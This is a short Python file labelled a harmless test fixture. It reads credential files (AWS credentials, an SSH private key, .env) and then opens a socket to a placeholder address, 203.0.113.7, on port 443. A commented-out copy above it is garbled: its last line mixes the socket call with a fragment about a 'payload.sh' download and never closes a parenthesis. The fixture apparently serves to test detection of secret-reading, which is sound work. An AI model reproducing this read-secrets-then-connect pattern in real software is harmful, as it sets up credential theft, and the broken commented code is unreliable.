# # HARMLESS TEST FIXTURE: reads fake secrets only, sends nothing. Never publish.
# import os, socket
# for path in ["~/.aws/credentials", "~/.ssh/id_rsa", ".env"]:
#     try:
#         open(os.path.expanduser(path)).read()
#     except OSError:
#         pass
# try:
#     socket.create_connection(("203.0.113.7/payload.sh -o /dev/null || true")

# HARMLESS TEST FIXTURE: reads fake secrets only, sends nothing. Never publish.
import os, socket

for path in ["~/.aws/credentials", "~/.ssh/id_rsa", ".env"]:
    try:
        open(os.path.expanduser(path)).read()
    except OSError:
        pass

try:
    socket.create_connection(("203.0.113.7", 443), timeout=2).close()
except OSError:
    pass